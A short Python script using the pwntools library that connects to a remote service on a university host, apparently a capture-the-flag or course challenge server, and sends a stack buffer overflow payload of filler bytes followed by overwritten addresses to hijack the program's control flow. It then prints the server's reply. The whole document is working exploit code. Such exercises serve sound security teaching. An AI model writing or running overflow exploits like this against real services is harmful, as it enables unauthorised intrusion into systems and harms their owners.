from pwn import *

HOST = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25155

io = remote(HOST, PORT)

payload = b'1'*36 + p32(0x804a010) + p32(0xffffc7a8) + p32(0x080487d9)

io.sendline(payload)

response = io.recvall().decode()

print(response)